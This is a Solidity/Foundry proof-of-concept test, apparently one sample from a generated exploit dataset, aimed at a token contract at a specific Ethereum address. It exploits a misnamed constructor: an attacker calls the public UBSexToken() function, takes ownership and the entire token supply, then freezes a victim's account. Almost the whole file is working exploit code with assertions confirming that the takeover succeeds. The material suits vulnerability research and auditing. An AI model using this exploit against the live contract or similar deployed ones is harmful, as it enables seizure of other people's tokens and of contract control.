// SPDX-License-Identifier: MIT
// sample_id: ac_cve_extra/ethereum@0x9924a7e3a2756ab8b9a828485f052b6693aaa33e
// Bug: Misnamed constructor: UBSexToken() is a plain public function, so anyone can call it and set the owner to msg.sender.
// Test: attacker calls UBSexToken(), becomes owner() with the whole supply and can then call onlyOwner freezeAccount().
// Written by researchx-executor (no external LLM worker).
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

contract BAFCToken_poc is Test {
    address deployer = address(0xD0D0);
    address attacker = address(0xBAD);
    address victim = address(0xBEEF);
    address t;

    function _call(address who, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who);
        (ok, ret) = t.call(data);
    }
    function _u(bytes memory data) internal view returns (uint256) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (uint256));
    }
    function _a(bytes memory data) internal view returns (address) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (address));
    }

    function setUp() public {
        vm.deal(deployer, 100 ether); vm.deal(victim, 100 ether); vm.deal(attacker, 1 ether);
        vm.prank(deployer);
        t = deployCode("BAFCToken.sol:BAFCToken");

    }

    function test_UBSexToken_attackerTakesOwnership() public {
        assertTrue(_a(abi.encodeWithSignature("owner()")) != attacker);
        (bool okBefore,) = _call(attacker, abi.encodeWithSignature("freezeAccount(address,bool)", address(0xBEEF), true));
        assertFalse(okBefore, "privileged call blocked before");
        (bool ok,) = _call(attacker, abi.encodeWithSignature("UBSexToken()"));
        assertTrue(ok, "unprivileged call to UBSexToken succeeds");
        assertEq(_a(abi.encodeWithSignature("owner()")), attacker, "attacker is now owner");
        (bool okAfter,) = _call(attacker, abi.encodeWithSignature("freezeAccount(address,bool)", address(0xBEEF), true));
        assertTrue(okAfter, "privileged call allowed after");
    }
    function test_UBSexToken_attackerGetsSupply() public {
        (bool ok,) = _call(attacker, abi.encodeWithSignature("UBSexToken()"));
        assertTrue(ok);
        assertEq(_u(abi.encodeWithSignature("balanceOf(address)", attacker)), _u(abi.encodeWithSignature("totalSupply()")));
        assertGt(_u(abi.encodeWithSignature("totalSupply()")), 0);
    }
}
